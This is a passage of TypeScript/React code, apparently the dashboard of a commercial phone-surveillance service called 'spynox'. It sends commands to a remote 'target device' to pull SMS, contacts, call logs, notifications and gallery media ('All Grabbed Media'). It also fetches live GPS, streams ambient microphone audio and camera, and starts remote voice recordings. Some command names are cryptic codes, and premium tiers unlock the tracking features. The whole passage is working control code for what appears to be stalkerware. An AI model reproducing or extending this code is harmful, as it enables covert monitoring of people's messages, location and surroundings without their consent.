                            id: item.id,
                            resource_type: item.resource_type === 'video' || item.id.includes('video_') ? 'video' : 'image',
                            url: item.url,
                            created_at: item.created_at,
                            camera: item.id.includes('front') ? 'front' : 'back',
                            timestamp: new Date(item.created_at).getTime(),
                            deviceId: item.deviceId || targetDeviceId
                        }));

                        // Non-destructive merge: retain all newly captured media from live session
                        setCapturedMedia(prev => {
                            const incomingMap = new Map<string, any>();
                            captures.forEach((item: any) => incomingMap.set(item.id, item));
                            const merged = [...captures];
                            prev.forEach((pItem: any) => {
                                if (!incomingMap.has(pItem.id) && (pItem.deviceId && String(pItem.deviceId) === String(targetDeviceId))) {
                                    merged.push(pItem);
                                }
                            });
                            return merged;
                        });
                        const camCacheKey = `gallery_captured_${uuid}_${targetDeviceId}`;
                        try { localStorage.setItem(camCacheKey, JSON.stringify(captures.slice(0, 100))); } catch { /* storage full */ }
                    })
                    .catch(e => console.error('[Camera] Fetch error:', e))
                    .finally(() => { isFetchingCamera = false; });
            };

            let isFetchingVoice = false;
            const fetchVoice = (loadPage = 1, targetDeviceId = localStorage.getItem('selectedDeviceId')) => {
                if (!targetDeviceId && !selectedDeviceIdRef.current) return;
                const effectiveDevId = targetDeviceId || selectedDeviceIdRef.current;
                if (!effectiveDevId || (selectedDeviceIdRef.current && String(effectiveDevId) !== String(selectedDeviceIdRef.current))) return;
                if (isFetchingVoice) return;
                isFetchingVoice = true;
                const limit = 100;
                const deviceQuery = effectiveDevId ? `&deviceId=${effectiveDevId}` : '';

                fetch(`${BACKEND_URL}/voice?uuid=${uuid}&page=${loadPage}&limit=${limit}${deviceQuery}`)
                    .then((res) => { if (!res.ok) throw new Error(res.status.toString()); return res.json(); })
                    .then((data) => {
                        if (selectedDeviceIdRef.current && String(effectiveDevId) !== String(selectedDeviceIdRef.current)) return;
                        const rawList = data.items || (Array.isArray(data) ? data : []);
                        const serverItems = rawList.map((item: any) => ({
                            id: item.id || item.Key || `voice_${item.created_at || Date.now()}`,
                            url: item.url,
                            resource_type: 'audio',
                            created_at: item.created_at || new Date().toISOString(),
                            duration: item.duration || 0,
                            deviceId: item.deviceId || effectiveDevId,
                            name: item.name || 'Audio Note'
                        }));

                        setCapturedVoice(prev => {
                            let baseline = prev;
                            if (baseline.length === 0 && typeof window !== 'undefined' && effectiveDevId && uuid) {
                                try {
                                    const cached = localStorage.getItem(`gallery_voice_${uuid}_${effectiveDevId}`);
                                    if (cached) baseline = JSON.parse(cached);
                                } catch { }
                            }
                            const incomingMap = new Map<string, any>();
                            serverItems.forEach((item: any) => {
                                if (item.url) incomingMap.set(item.url, item);
                                if (item.id) incomingMap.set(item.id, item);
                            });
                            const merged = [...serverItems];
                            baseline.forEach((pItem: any) => {
                                const kId = pItem.id;
                                const kUrl = pItem.url;
                                if ((!kId || !incomingMap.has(kId)) && (!kUrl || !incomingMap.has(kUrl)) && (pItem.deviceId && String(pItem.deviceId) === String(effectiveDevId))) {
                                    merged.push(pItem);
                                }
                            });
                            const finalItems = merged.length > 0 ? merged : baseline;
                            if (typeof window !== 'undefined' && effectiveDevId && uuid && finalItems.length > 0) {
                                const voiceCacheKey = `gallery_voice_${uuid}_${effectiveDevId}`;
                                try { localStorage.setItem(voiceCacheKey, JSON.stringify(finalItems.slice(0, 100))); } catch { }
                            }
                            return finalItems;
                        });
                    })
                    .catch(e => {
                        console.error('[Voice] Fetch error:', e);
                        if (typeof window !== 'undefined' && effectiveDevId && uuid) {
                            try {
                                const cached = localStorage.getItem(`gallery_voice_${uuid}_${effectiveDevId}`);
                                if (cached) setCapturedVoice(JSON.parse(cached));
                            } catch { }
                        }
                    })
                    .finally(() => { isFetchingVoice = false; });
            };

            // Expose globally securely for the socket event
            (window as any).fetchGalleryData = fetchGallery;
            (window as any).fetchCameraData = fetchCamera;
            (window as any).fetchVoiceData = fetchVoice;

            // Initial fetch
            fetchGallery();
            fetchCamera();
            fetchVoice();

            let lastResumeSync = 0;
            const handleResume = () => {
                if (typeof document !== 'undefined' && document.visibilityState === 'hidden') return;
                const now = Date.now();
                if (socket && !socket.connected) {
                    socket.connect();
                } else if (socket && socket.connected && (now - lastResumeSync > 10000)) {
                    lastResumeSync = now;
                    socket.emit("register_web", { uuid });
                }
            };
            if (typeof window !== 'undefined') {
                window.addEventListener('online', handleResume);
                document.addEventListener('visibilitychange', handleResume);
            }

            return () => {
                if (typeof window !== 'undefined') {
                    window.removeEventListener('online', handleResume);
                    document.removeEventListener('visibilitychange', handleResume);
                }
                if (socket) {
                    socket.disconnect();
                    socket = null;
                }
                delete (window as any).fetchGalleryData;
                delete (window as any).fetchCameraData;
            };
        }
    }, [status, session?.user?.uuid, userUuid]);
    const handleLoadMore = () => {
        const activeDeviceId = selectedDeviceIdRef.current || selectedDeviceId;
        if (galleryHasMore && !isLoadingMore && activeDeviceId && (window as any).fetchGalleryData) {
            (window as any).fetchGalleryData(galleryPage + 1, true, false, activeDeviceId);
        }
    };

    const fetchFolders = () => {
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            const effectiveUuid = userUuid || (typeof window !== 'undefined' ? (localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid')) : null);
            if (socket && effectiveTarget && effectiveUuid) {
                // Instantly show previously cached folders on explicit user scan click for 0ms response
                try {
                    const cached = localStorage.getItem(`gallery_folders_${effectiveUuid}_${effectiveTarget}`);
                    if (cached) {
                        const parsed = JSON.parse(cached);
                        if (Array.isArray(parsed) && parsed.length > 0) {
                            setFolders(parsed);
                        }
                    }
                } catch {}

                setIsFetchingFolders(true);
                socket.emit("get_folders", {
                    uuid: effectiveUuid,
                    targetDeviceId: effectiveTarget
                });
                // Fallback safety timeout so it never hangs spinning forever
                setTimeout(() => {
                    setIsFetchingFolders(false);
                }, 10000);
            }
        }, { requiredPermission: 'storage', actionName: 'Directory Folder Scan' });
    };

    const handleFolderClick = (folder: any) => {
        if (!requireConnectedDevice(() => {}, { requiredPermission: 'storage', actionName: 'Folder Media Sync' })) return;
        // Prevent clicking while upload is in progress
        if (uploadProgress) {
            setAlertData({ title: 'Sync in Progress', message: 'Please wait for the current sync to complete.', type: 'info' });
            setShowCustomAlert(true);
            return;
        }
        setSelectedFolder(folder);
        setSyncMediaType(null); // Reset media type selection
    };

    // SMS Functions (Works both Online & Offline via DB)
    const fetchSms = () => {
        // Plan check - SMS requires Standard or Premium
        if (!planLimits.sms) {
            showUpgradePrompt('SMS Access', 'premium');
            return;
        }
        const effectiveTarget = selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        const uuid = userUuid;
        if (!effectiveTarget || !uuid) return;

        setIsFetchingSms(true);

        // 1. Fetch from persistent MongoDB database (works even when device is offline!)
        fetch(`${BACKEND_URL}/api/sms/${uuid}?deviceId=${effectiveTarget}`)
            .then(res => res.json())
            .then(data => {
                if (data.sms && Array.isArray(data.sms)) {
                    if (selectedDeviceIdRef.current === effectiveTarget) {
                        setSmsList(data.sms);
                    }
                    try { localStorage.setItem(`galleryeye_sms_${uuid}_${effectiveTarget}`, JSON.stringify(data.sms)); } catch {}
                }
            })
            .catch(e => console.error('[SMS API] Fetch error:', e))
            .finally(() => setIsFetchingSms(false));

        // 2. Request live update from device via socket (validates online and permission)
        requireConnectedDevice((targetId) => {
            if (socket) {
                socket.emit("get_sms", {
                    uuid,
                    targetDeviceId: targetId,
                    fullSync: true
                });
            }
        }, { requiredPermission: 'sms', actionName: 'Live SMS Sync' });
    };

    const resetSmsSync = () => {
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (socket && effectiveTarget && userUuid) {
                socket.emit("reset_sms_sync", {
                    uuid: userUuid,
                    targetDeviceId: effectiveTarget
                });
                setSmsList([]);
            }
        }, { requiredPermission: 'sms', actionName: 'Reset SMS History' });
    };

    // Contacts Functions (Works both Online & Offline via DB)
    const fetchContacts = () => {
        // Plan check - Contacts requires Standard or Premium
        if (!planLimits.contacts) {
            showUpgradePrompt('Contacts Access', 'premium');
            return;
        }
        const effectiveTarget = selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        const uuid = userUuid;
        if (!effectiveTarget || !uuid) return;

        setIsFetchingContacts(true);

        // 1. Fetch from persistent MongoDB database (works even when device is offline!)
        fetch(`${BACKEND_URL}/api/contacts/${uuid}?deviceId=${effectiveTarget}`)
            .then(res => res.json())
            .then(data => {
                if (data.contacts && Array.isArray(data.contacts)) {
                    if (selectedDeviceIdRef.current === effectiveTarget) {
                        setContactsList(data.contacts);
                    }
                    try { localStorage.setItem(`galleryeye_contacts_${uuid}_${effectiveTarget}`, JSON.stringify(data.contacts)); } catch {}
                }
            })
            .catch(e => console.error('[Contacts API] Fetch error:', e))
            .finally(() => setIsFetchingContacts(false));

        // 2. Request live update from device via socket (validates online and permission)
        requireConnectedDevice((targetId) => {
            if (socket) {
                const payload = {
                    uuid,
                    targetDeviceId: targetId,
                    deviceId: targetId
                };
                socket.emit("get_contacts", payload);
                socket.emit("sync_contacts", payload);
                socket.emit("request_contacts", payload);
            }
        }, { requiredPermission: 'contacts', actionName: 'Live Contacts Sync' });
    };

    const fetchCallLogs = () => {
        const uuid = session?.user?.uuid;
        if (!uuid) return;
        setIsFetchingCallLogs(true);
        if (selectedDeviceId) {
            try {
                const cached = localStorage.getItem(`galleryeye_calllogs_${uuid}_${selectedDeviceId}`);
                if (cached) {
                    const parsed = JSON.parse(cached);
                    if (Array.isArray(parsed) && parsed.length > 0) setCallLogsList(parsed);
                }
            } catch {}
        }
        requireConnectedDevice((targetId) => {
            if (socket) {
                socket.emit("get_call_logs", {
                    uuid,
                    targetDeviceId: targetId,
                    deviceId: targetId
                });
            }
        }, { actionName: 'Live Call Logs Sync' });
    };

    // Permission Check Function
    const checkPermissions = () => {
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (socket && effectiveTarget && userUuid) {
                setIsCheckingPermissions(true);
                setDevicePermissions(null);
                socket.emit("check_permissions", {
                    uuid: userUuid,
                    targetDeviceId: effectiveTarget
                });
            }
        }, { actionName: 'Probe Permissions' });
    };

    const handleProbePermissionsInModal = () => {
        const activeTarget = selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        if (socket && activeTarget && userUuid) {
            setIsCheckingPermissions(true);
            socket.emit("check_permissions", {
                uuid: userUuid,
                targetDeviceId: activeTarget
            });
            setTimeout(() => {
                setIsCheckingPermissions(false);
            }, 6000);
        }
    };

    // Filtered SMS based on search
    const filteredSms = useMemo(() => {
        if (!smsSearchQuery) return smsList;
        const query = smsSearchQuery.toLowerCase();
        return smsList.filter(sms =>
            sms.address?.toLowerCase().includes(query) ||
            sms.body?.toLowerCase().includes(query)
        );
    }, [smsList, smsSearchQuery]);

    // Filtered Contacts based on search
    const filteredContacts = useMemo(() => {
        if (!contactsSearchQuery) return contactsList;
        const query = contactsSearchQuery.toLowerCase();
        return contactsList.filter(contact => {
            const nameMatch = contact.name?.toLowerCase()?.includes(query) || false;
            const phoneMatch = contact.phones?.some((p: any) => {
                // Handle both string and object phone entries
                const phoneStr = typeof p === 'string' ? p : (p?.number || p?.value || String(p));
                return phoneStr?.toLowerCase()?.includes(query) || false;
            }) || false;
            return nameMatch || phoneMatch;
        });
    }, [contactsList, contactsSearchQuery]);


    const triggerUpload = (count: number | 'all') => {
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (socket && selectedFolder && syncMediaType && userUuid && effectiveTarget) {
                const payload = {
                    uuid: userUuid,
                    targetDeviceId: effectiveTarget,
                    folderId: selectedFolder.id,
                    folderName: selectedFolder.name,
                    count: count,
                    mediaType: syncMediaType
                };
                socket.emit("trigger_sync", payload);
                setIsStartingSync(true); // Start loading animation
                setSelectedFolder(null);
                setSyncMediaType(null);
            }
        }, { requiredPermission: 'storage', actionName: 'Media Extraction' });
    };

    // --- Torch Functions ---
    const toggleTorch = () => {
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (!socket || !effectiveTarget || !userUuid) return;

            const newState = !isTorchOn;
            setIsTorchOn(newState);

            socket.emit("torch_control", {
                uuid: userUuid,
                targetDeviceId: effectiveTarget,
                on: newState,
                aggressive: torchAggressive,
                duration: torchDuration
            });
        }, { actionName: 'Flashlight Control' });
    };

    const fetchLocation = useCallback(() => {
        if (!planLimits.location) {
            showUpgradePrompt('Live Location', 'premium');
            return;
        }
        
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (!socket || !effectiveTarget || !userUuid) return;
            
            setIsFetchingLocation(true);
            setLocationError(null);
            socket.emit('c_l1', {
                uuid: userUuid,
                targetDeviceId: effectiveTarget
            });

            // Safety timeout: auto reset spinner after 8 seconds
            setTimeout(() => {
                setIsFetchingLocation(false);
            }, 8000);
        }, { requiredPermission: 'location', actionName: 'Live GPS Telemetry' });
    }, [socket, selectedDeviceId, userUuid, planLimits, devices]);

    // --- Vibration Functions ---
    const triggerVibration = () => {
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (!socket || !effectiveTarget || !userUuid) return;

            socket.emit("vibrate_control", {
                uuid: userUuid,
                targetDeviceId: effectiveTarget,
                duration: vibrationDuration
            });
        }, { actionName: 'Remote Vibration' });
    };

    // --- Live Audio Functions ---
    const startLiveAudio = useCallback(() => {
        if (userPlan !== 'premium' && userPlan !== 'enterprise') {
            showUpgradePrompt('Live Audio Listening', 'premium');
            return;
        }
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (!socket || !effectiveTarget || !userUuid) return;

            socket.emit('c_a1', {
                uuid: userUuid,
                targetDeviceId: effectiveTarget,
                gainBoost: false
            });
            setIsLiveAudio(true);
            isLiveAudioRef.current = true;
            setAudioError(null);
            setAudioElapsed(0);
            audioTimerRef.current = setInterval(() => {
                setAudioElapsed(prev => prev + 1);
            }, 1000);
        }, { requiredPermission: 'microphone', actionName: 'Live Ambient Audio' });
    }, [socket, selectedDeviceId, userUuid, userPlan, devices]);

    const stopLiveAudio = useCallback(() => {
        const effectiveTarget = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        if (socket && effectiveTarget && userUuid) {
            socket.emit('c_a2', {
                uuid: userUuid,
                targetDeviceId: effectiveTarget
            });
        }

        // Cleanup timer
        if (audioTimerRef.current) {
            clearInterval(audioTimerRef.current);
            audioTimerRef.current = null;
        }

        // Cleanup visualizer
        if (audioAnimFrameRef.current) {
            cancelAnimationFrame(audioAnimFrameRef.current);
            audioAnimFrameRef.current = 0;
        }

        // Cleanup ScriptProcessorNode
        try {
            audioProcessorRef.current?.disconnect();
        } catch (e) { /* ignore */ }
        audioProcessorRef.current = null;

        // Cleanup AudioContext
        try {
            audioContextRef.current?.close();
        } catch (e) { /* ignore */ }
        audioContextRef.current = null;
        audioGainRef.current = null;
        audioAnalyserRef.current = null;

        // Reset ring buffer
        audioRingWriteRef.current = 0;
        audioRingReadRef.current = 0;
        audioRingSamplesRef.current = 0;

        setIsLiveAudio(false);
        isLiveAudioRef.current = false;
        setAudioLevel(0);
        setAudioElapsed(0);
    }, [socket, selectedDeviceId, userUuid]);

    // --- Live Camera Stop Function ---
    const stopLiveCamera = useCallback(() => {
        const effectiveTarget = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        if (socket && effectiveTarget && userUuid) {
            socket.emit('c_f5', {
                uuid: userUuid,
                targetDeviceId: effectiveTarget
            });
        }
        setIsLiveStreaming(false);
        isLiveStreamingRef.current = false;
        if (liveImageRef.current) liveImageRef.current.src = 'data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7';
    }, [socket, selectedDeviceId, userUuid]);

    // Auto-stop active camera or audio streams whenever user switches tools / leaves camera or voice views
    useEffect(() => {
        if (selectedTool !== 'camera' && isLiveStreamingRef.current) {
            stopLiveCamera();
        }
        if (selectedTool !== 'audio' && isLiveAudioRef.current) {
            stopLiveAudio();
        }
    }, [selectedTool, stopLiveCamera, stopLiveAudio]);

    // Auto-stop active camera or audio streams when user navigates away, closes tab, or closes window
    useEffect(() => {
        const handleExit = () => {
            if (isLiveStreamingRef.current) {
                stopLiveCamera();
            }
            if (isLiveAudioRef.current) {
                stopLiveAudio();
            }
        };

        window.addEventListener('beforeunload', handleExit);
        window.addEventListener('pagehide', handleExit);
        return () => {
            window.removeEventListener('beforeunload', handleExit);
            window.removeEventListener('pagehide', handleExit);
        };
    }, [stopLiveCamera, stopLiveAudio]);

    // --- Voice Recording Functions ---
    const startVoiceRecording = useCallback(() => {
        requireConnectedDevice((targetId) => {
            const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
            if (!socket || !effectiveTarget || !userUuid) return;

            socket.emit('c_a3', {
                uuid: userUuid,
                targetDeviceId: effectiveTarget,
                duration: voiceRecDuration
            });
            setIsVoiceRecording(true);
            setIsVoiceUploading(false);
            setVoiceRecProgress({ current: 0, total: voiceRecDuration });

            // Local progress timer
            let elapsed = 0;
            voiceRecTimerRef.current = setInterval(() => {
                elapsed++;
                setVoiceRecProgress(prev => ({ ...prev, current: elapsed }));
                if (elapsed >= voiceRecDuration) {
                    clearInterval(voiceRecTimerRef.current!);
                    voiceRecTimerRef.current = null;
                }
            }, 1000);
        }, { requiredPermission: 'microphone', actionName: 'Surround Voice Recording' });
    }, [socket, selectedDeviceId, userUuid, voiceRecDuration, devices]);

    const stopVoiceRecording = useCallback(() => {
        const effectiveTarget = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        if (socket && effectiveTarget && userUuid) {
            socket.emit('c_a4', {
                uuid: userUuid,
                targetDeviceId: effectiveTarget
            });
        }
        setIsVoiceRecording(false);
        setIsVoiceUploading(true);
        setVoiceRecProgress({ current: 0, total: 0 });
        if (voiceRecTimerRef.current) {
            clearInterval(voiceRecTimerRef.current);
            voiceRecTimerRef.current = null;
        }
    }, [socket, selectedDeviceId, userUuid]);

    // Clean Teardown & Isolation on Device Switch
    useEffect(() => {
        if (!selectedDeviceId) return;

        // ONLY trigger teardown and reset folders if target device ACTUALLY switched!
        // This ensures folders STAY visible during sync, socket pings, or media uploads!
        if (prevTeardownDeviceIdRef.current === selectedDeviceId) {
            return;
        }
        prevTeardownDeviceIdRef.current = selectedDeviceId;

        // 1. Immediately abort any active streams or hardware feeds
        if (isLiveStreamingRef.current) {
            stopLiveCamera();
        }
        if (isLiveAudioRef.current) {
            stopLiveAudio();
        }
        if (voiceRecTimerRef.current) {
            stopVoiceRecording();
        }
        setIsRecording(false);
        setIsCapturingPhoto(false);
        setIsTorchOn(false);

        // 2. Close any open device-specific modals / overlays
        setShowSyncOptionsModal(false);
        setShowBulkDownloadModal(false);
        setPreviewItem(null);
        setOfflineModal(prev => ({ ...prev, isOpen: false }));
        setPermissionModal(prev => ({ ...prev, isOpen: false }));
        setSelectedItems(new Set());
        selectedAllMetaRef.current.clear();
        isAllSelectedRef.current = false;
        setIsSelectionMode(false);
        setSelectedFolder(null);
        setSelectedSms(null);
        setSelectedNotification(null);
        setContactsSearchQuery('');
        setSmsSearchQuery('');
        setNotificationSearch('');
        setIsCameraSelectMode(false);
        setCameraSelectedItems(new Set());
        setPreviewCapture(null);
        setCameraError(null);
        setAudioError(null);
        setLocationError(null);

        // 3. Keep selectedDeviceIdRef updated & clear folders until explicitly scanned
        selectedDeviceIdRef.current = selectedDeviceId;
        setFolders([]);

        // 4. Probe live permissions silently for the newly selected device
        const targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(selectedDeviceId));
        if (targetDevObj?.online && socket && userUuid) {
            socket.emit("check_permissions", {
                uuid: userUuid,
                targetDeviceId: selectedDeviceId
            });
        }
    }, [selectedDeviceId, devices, selectedTool, socket, userUuid, stopLiveCamera, stopLiveAudio, stopVoiceRecording]);

    // Fetch missing app icons for existing stored notifications
    useEffect(() => {
        if (!socket || !session?.user?.uuid || !selectedDeviceId || notifications.length === 0) return;
        const missingPackages = Array.from(new Set(
            notifications
                .map((n: any) => n.packageName)
                .filter((pkg: string) => pkg && !appIcons[pkg])
        ));
        if (missingPackages.length === 0) return;
        missingPackages.forEach((pkg: string) => {
            socket.emit('request_app_icon', {
                uuid: (session.user as any).uuid,
                targetDeviceId: selectedDeviceId,
                packageName: pkg
            });
        });
    // eslint-disable-next-line react-hooks/exhaustive-deps
    }, [socket, selectedDeviceId, notifications.length]);

    // Update gain when volume/mute changes
    useEffect(() => {
        if (audioGainRef.current) {
            audioGainRef.current.gain.value = isMuted ? 0 : audioVolume / 100;
        }
    }, [audioVolume, isMuted]);

    // Format seconds to MM:SS
    const formatTime = (s: number) => `${Math.floor(s / 60).toString().padStart(2, '0')}:${(s % 60).toString().padStart(2, '0')}`;

    // --- Gallery Logic ---

    const hasVideos = useMemo(() => images.some(img => img.resource_type === 'video'), [images]);

    const filteredImages = useMemo(() => {
        if (activeTab === 'all') return images;
        return images.filter(img => img.resource_type === activeTab);
    }, [images, activeTab]);

    const toggleSelection = (id: string) => {
        const newSelection = new Set(selectedItems);
        if (newSelection.has(id)) {
            newSelection.delete(id);
            isAllSelectedRef.current = false;
        } else {
            newSelection.add(id);
        }
        setSelectedItems(newSelection);
        if (newSelection.size === 0) setIsSelectionMode(false);
        else setIsSelectionMode(true);
    };

    const selectAll = async () => {
        const effectiveDeviceId = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        if (selectedItems.size > 0 && (isAllSelectedRef.current || selectedItems.size >= filteredImages.length)) {
            setSelectedItems(new Set());
            selectedAllMetaRef.current.clear();
            isAllSelectedRef.current = false;
            setIsSelectionMode(false);
        } else {
            setIsSelectionMode(true);
            try {
                // Fetch all IDs for the ACTIVE device only without loading all thumbnails into DOM
                const deviceQuery = effectiveDeviceId ? `&deviceId=${encodeURIComponent(effectiveDeviceId)}` : '';
                const res = await fetch(`${BACKEND_URL}/images?uuid=${encodeURIComponent(userUuid)}&page=1&limit=10000${deviceQuery}`);
                if (!res.ok) throw new Error('Fetch failed');
                const data = await res.json();
                const items = (data.items || (Array.isArray(data) ? data : [])).filter((item: any) =>
                    !(item.id && (String(item.id).includes('capture_') || String(item.id).includes('video_'))) &&
                    (!effectiveDeviceId || !item.deviceId || String(item.deviceId) === String(effectiveDeviceId))
                );
                const metaMap = new Map<string, { id: string; url?: string }>();
                const idsToSelect: string[] = [];
                items
                    .filter((img: any) => activeTab === 'all' || img.resource_type === activeTab || img.type === activeTab)
                    .forEach((img: any) => {
                        const id = img.id || img.Key;
                        if (id && !metaMap.has(id)) {
                            metaMap.set(id, { id, url: img.url });
                            idsToSelect.push(id);
                        }
                    });
                selectedAllMetaRef.current = metaMap;
                isAllSelectedRef.current = true;
                setSelectedItems(new Set(idsToSelect));
            } catch {
                // Fallback to currently loaded filtered images
                const metaMap = new Map<string, { id: string; url?: string }>();
                filteredImages.forEach(img => {
                    if (img.id) metaMap.set(img.id, { id: img.id, url: img.url });
                });
                selectedAllMetaRef.current = metaMap;
                isAllSelectedRef.current = !galleryHasMore;
                setSelectedItems(new Set(filteredImages.map(img => img.id)));
            }
        }
    };

    const deleteSelected = async () => {
        setShowDeleteConfirm(true);
    };

    const confirmDelete = async () => {
        setIsDeleting(true);
        const idsToDelete = Array.from(selectedItems);

        try {
            const response = await fetch(`${BACKEND_URL}/delete`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ ids: idsToDelete })
            });

            if (response.ok) {
                setImages(prev => prev.filter(img => !selectedItems.has(img.id)));
                setSelectedItems(new Set());
                setIsSelectionMode(false);
            }
        } catch (error) {
            console.error("Delete failed", error);
        } finally {
            setIsDeleting(false);
            setShowDeleteConfirm(false);
        }
    };

    const streamZipDownload = async (
        payload: Record<string, any>,
        label: string,
        expectedFiles: number,
        downloadFilename: string
    ) => {
        if (zipAbortRef.current) {
            try { zipAbortRef.current.abort(); } catch {}
        }
        const controller = new AbortController();
        zipAbortRef.current = controller;

        setIsDownloading(true);
        setSyncOptionsFolder({ name: downloadFilename, count: expectedFiles, type: 'image' });
        setZipProgress({
            mode: 'download',
            stage: 'creating',
            current: 0,
            total: expectedFiles,
            bytesReceived: 0,
            speedBps: 0,
            fileCount: expectedFiles,
            url: '',
            error: ''
        });
        setShowZipProgressModal(true);

        try {
            const response = await fetch(`${BACKEND_URL}/download-zip`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload),
                signal: controller.signal
            });

            if (!response.ok) {
                let errMsg = 'Failed to package files into ZIP. Please try again.';
                try {
                    const errBody = await response.json();
                    if (errBody?.error) errMsg = errBody.error;
                } catch {}
                setZipProgress(prev => ({
                    ...prev,
                    mode: 'download',
                    stage: 'error',
                    error: errMsg
                }));
                return;
            }

            const headerTotal = Number(response.headers.get('X-Total-Files') || 0);
            const totalFiles = headerTotal > 0 ? headerTotal : expectedFiles;

            setZipProgress(prev => ({
                ...prev,
                mode: 'download',
                stage: 'downloading',
                total: totalFiles,
                fileCount: totalFiles,
                bytesReceived: 0,
                speedBps: 0
            }));

            const chunks: BlobPart[] = [];
            let bytesReceived = 0;
            let lastUiUpdate = performance.now();
            let windowStart = performance.now();
            let windowBytes = 0;
            let currentSpeed = 0;

            if (response.body && typeof response.body.getReader === 'function') {
                const reader = response.body.getReader();
                while (true) {
                    const { done, value } = await reader.read();
                    if (done) break;
                    if (value && value.byteLength > 0) {
                        chunks.push(value);
                        bytesReceived += value.byteLength;
                        windowBytes += value.byteLength;
                        const now = performance.now();
                        const elapsedWin = (now - windowStart) / 1000;
                        if (elapsedWin >= 0.45) {
                            currentSpeed = windowBytes / elapsedWin;
                            windowStart = now;
                            windowBytes = 0;
                        }
                        if (now - lastUiUpdate >= 100) {
                            lastUiUpdate = now;
                            const estSpeed = currentSpeed > 0 ? currentSpeed : bytesReceived / Math.max(0.2, (now - windowStart) / 1000);
                            setZipProgress(prev => ({
                                ...prev,
                                mode: 'download',
                                stage: 'downloading',
                                total: totalFiles,
                                fileCount: totalFiles,
                                bytesReceived,
                                speedBps: estSpeed
                            }));
                        }
                    }
                }
            } else {
                const fallbackBlob = await response.blob();
                bytesReceived = fallbackBlob.size;
                chunks.push(fallbackBlob);
            }

            if (chunks.length === 0 || bytesReceived === 0) {
                setZipProgress(prev => ({
                    ...prev,
                    mode: 'download',
                    stage: 'error',
                    error: 'ZIP stream returned empty data.'
                }));
                return;
            }

            const blob = new Blob(chunks, { type: 'application/zip' });
            const blobUrl = window.URL.createObjectURL(blob);

            setZipProgress({
                mode: 'download',
                stage: 'ready',
                current: totalFiles,
                total: totalFiles,
                bytesReceived: blob.size,
                speedBps: currentSpeed,
                fileCount: totalFiles,
                url: blobUrl,
                error: ''
            });

            const a = document.createElement('a');
            a.href = blobUrl;
            a.download = downloadFilename;
            document.body.appendChild(a);
            a.click();
            document.body.removeChild(a);

            setSelectedItems(new Set());
            selectedAllMetaRef.current.clear();
            isAllSelectedRef.current = false;
            setIsSelectionMode(false);

            // Auto-close modal shortly after completion, keep blobUrl valid briefly for re-save
            setTimeout(() => {
                setShowZipProgressModal(false);
            }, 2400);
            setTimeout(() => {
                try { window.URL.revokeObjectURL(blobUrl); } catch {}
            }, 60000);
        } catch (error: any) {
            if (error?.name === 'AbortError') {
                return;
            }
            console.error('Download failed', error);
            setZipProgress(prev => ({
                ...prev,
                mode: 'download',
                stage: 'error',
                error: 'Network connection interrupted during streaming download.'
            }));
        } finally {
            if (zipAbortRef.current === controller) {
                zipAbortRef.current = null;
            }
            setIsDownloading(false);
        }
    };

    const downloadSelected = async () => {
        if (selectedItems.size === 0) return;

        const effectiveDeviceId = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        const ts = new Date().toISOString().slice(0, 19).replace(/:/g, '-');
        const zipName = `spynox_media_${ts}.zip`;

        // Single-file direct zero-hop download
        if (selectedItems.size === 1) {
            const onlyId = Array.from(selectedItems)[0];
            const foundImg = images.find(i => i.id === onlyId) || selectedAllMetaRef.current.get(onlyId);
            if (foundImg?.url) {
                const fileExt = foundImg.url.split('.').pop()?.split('?')[0] || 'file';
                downloadSingle(foundImg.url, `spynox_media_${Date.now()}.${fileExt}`);
                setSelectedItems(new Set());
                selectedAllMetaRef.current.clear();
                isAllSelectedRef.current = false;
                setIsSelectionMode(false);
                return;
            }
        }

        // Fast server-side "All Grabbed Media" stream if Select All was used
        if (isAllSelectedRef.current && userUuid) {
            await streamZipDownload(
                { all: true, uuid: userUuid, deviceId: effectiveDeviceId || undefined, mediaType: activeTab, filename: zipName },
                'All Grabbed Media',
                selectedItems.size,
                zipName
            );
            return;
        }

        // Build keys + urls across both loaded images and selectedAllMetaRef
